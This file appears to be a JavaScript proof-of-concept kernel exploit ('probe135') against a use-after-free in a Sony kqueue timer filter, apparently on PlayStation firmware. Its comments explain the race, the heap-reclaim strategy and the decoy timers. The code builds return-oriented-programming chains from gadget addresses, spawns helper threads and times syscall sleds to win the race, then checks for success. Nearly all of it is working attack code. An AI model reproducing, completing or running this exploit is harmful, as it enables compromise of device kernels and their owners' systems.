// probe135 — Sony EVFILT -15 ("kq hrt") free-with-queued-task UAF, proof attempt.
//
// 14.00 detach `0x8051f8c0` frees the 0x68 hook immediately; 14.20 `0x8051fca0`
// wraps that free in a "retry while the timer is in flight" loop.  The expiry
// task `0x8051f980` takes the kqueue mutex (kn+0x28 +0x18) before it touches
// the hook, so if our EV_DELETE wins that mutex the queued task later reads
// ta_func / ta_context out of freed memory.
//
// Build:
//   Kd : 384 decoy -15 knotes with tv_sec = -1.  A negative sec passes the
//        signed `cmp tv_sec,0x63` check, skips the 100 us clamp, and makes the
//        deadline "in the past": the wheel insert is O(1) (new head) and the
//        timer thread sees it expired at once, enqueueing its task during the
//        arm syscall itself.
//   K  : 6 victim -15 knotes (also past-deadline), armed after every decoy, so
//        their tasks sit behind the whole decoy set in the global taskqueue.
//   Two helper threads loop a *blocking* kevent GET on Kd (nevents=1).  Every
//        decoy task ends in knote_activate(), which wakes the sleepers; a
//        woken thread then takes Kd's mutex, scans, copies out, drops the
//        one-shot knote and re-blocks.  The worker therefore pays two wakeups
//        plus a competing GET syscall per decoy task, so the enqueue rate beats
//        the drain rate and a backlog forms ahead of the victims.
//        (Dropping a decoy knote there is safe: it becomes active only after
//        its own task has finished using the hook.)
//   After the arm, a getpid sled of increasing length precedes each
//        {EV_DELETE victim j; EV_ADD fresh 99 s -15 knote} pair.  The fresh
//        knote's malloc(0x68) reuses the just-freed hook (same thread/CPU,
//        LIFO), so a stale task calls 0x8051f980(new knote) and activates it
//        early.
//   Oracle: a non-blocking kevent GET on K after 50 ms returns an event for a
//        99 s reclaimer ident if the UAF fired.
//
// A miss is benign: either the task ran before the delete, or the delete
// cancelled a still-armed timer.  The one unsafe interleaving is a hit where
// the worker reaches the victim between the free and the reclaimer malloc
// (~1 us, inside one kevent syscall).
const P135_NDEC = 384;
const P135_NVIC = 6;
const P135_NTICK = 2;
const P135_SLEDS = [24, 72, 110, 150, 110, 50];
const P135_DEC_ID0 = 0x1000;
const P135_VIC_ID0 = 0x3000;
const P135_RCL_ID0 = 0x4000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  const KEVENT = S(0x1b4b0);       // 363, full stub
  const KQUEUE = S(0x1d2d0);       // 362, full stub
  const GETPID = S(0x1ba50);       // 20,  full stub (delay sled)
  const GETTIMEOFDAY = S(0x1d930); // 116, full stub
  const THR_NEW = S(0x1d470);      // 455, full stub
  const NANOSLEEP_RAX = 240;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const tsPast = m(16);
  write64(tsPast + 0, -1);
  write64(tsPast + 8, 0);
  const tsLong = m(16);
  write64(tsLong + 0, 99);
  write64(tsLong + 8, 0);
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep = m(16);
  write64(tsSleep + 0, 0);
  write64(tsSleep + 8, 50000000); // 50 ms

  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
    return p;
  };

  const EV_ADD = 0x1;
  const EV_DELETE = 0x2;
  const EV_ONESHOT = 0x10;

  // 384 past-deadline decoys, one batched changelist.
  const decCh = m(P135_NDEC * 0x20);
  for (let i = 0; i < P135_NDEC; i++)
    chAt(decCh, i, P135_DEC_ID0 + i, -15, EV_ADD | EV_ONESHOT, 0, tsPast, 0);

  // Victims (past deadline -> queued behind the decoys during this syscall).
  const vicCh = m(P135_NVIC * 0x20);
  for (let i = 0; i < P135_NVIC; i++)
    chAt(vicCh, i, P135_VIC_ID0 + i, -15, EV_ADD | EV_ONESHOT, 0, tsPast, 0);

  // Per-attempt {delete victim j, add 99 s reclaimer j} change pairs.
  const sweepCh = m(P135_NVIC * 2 * 0x20);
  for (let j = 0; j < P135_NVIC; j++) {
    chAt(sweepCh, j * 2 + 0, P135_VIC_ID0 + j, -15, EV_DELETE, 0, 0, 0);
    chAt(sweepCh, j * 2 + 1, P135_RCL_ID0 + j, -15, EV_ADD | EV_ONESHOT, 0, tsLong, 0);
  }

  const evbuf = m(8 * 0x20);
  const tv0 = m(16);
  const tv1 = m(16);
  const tv2 = m(16);

  // Helper threads: blocking kevent GET (nevents=1) on Kd, forever.
  const threads = [];
  for (let k = 0; k < P135_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    // thr entry = pop_rax, then a `ret` gadget, so the body is entered at
    // [H+16] whether the kernel starts rsp at H or at H-8 (pushed slot).
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0); // patched with the Kd fd slot after the kqueue call is planned
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0); // NULL timeout: block until a decoy activates
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  // rdi = Kd; r8/r9 are preserved across syscalls, so zero them once.
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  // Spawn the GET ticklers before the burst so they are already blocked on Kd.
  for (let k = 0; k < P135_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });

  // Arm the decoy burst (rdi was clobbered by the thr_new results).
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd2' });
  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P135_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });

  // rdi = K; arm the victims last.
  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK' });
  const vicSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, vicCh, t.pop_rdx, P135_NVIC, t.pop_rcx, 0, KEVENT, t.pop_rdi, vicSlot, t.store_rax],
    tag: 'vic',
  });

  // t0: right after the arm.
  calls.push({ raw: [t.pop_rdi, tv0, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv0' });

  // rdi must be K again (t0 clobbered it) and is preserved by kevent.
  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK2' });
  for (let j = 0; j < P135_NVIC; j++) {
    const sled = [];
    for (let i = 0; i < P135_SLEDS[j]; i++) sled.push(GETPID);
    if (sled.length) calls.push({ raw: sled, tag: 'sled' + j });
    const chg = sweepCh + j * 2 * 0x20;
    calls.push({
      raw: [t.pop_rsi, chg, t.pop_rdx, 2, t.pop_rcx, 0, KEVENT],
      tag: 'sw' + j,
    });
  }

  calls.push({ raw: [t.pop_rdi, tv1, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv1' });

  // 50 ms: let the queued stale tasks drain and run.
  calls.push({
    raw: [t.pop_rax, NANOSLEEP_RAX, t.pop_rdi, tsSleep, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep',
  });

  calls.push({ raw: [t.pop_rdi, tv2, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv2' });

  // Oracle: non-blocking GET on K.  Any event for a 0x400x ident is a hit.
  const getSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 8,
      t.pop_r9, tsZero,
      KEVENT,
      t.pop_rdi, getSlot,
      t.store_rax,
    ],
    tag: 'get',
  });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'ev', addr: evbuf, length: 64 },
    { tag: 'tv0', addr: tv0, length: 16 },
    { tag: 'tv1', addr: tv1, length: 16 },
    { tag: 'tv2', addr: tv2, length: 16 },
  ];
  return calls;
}
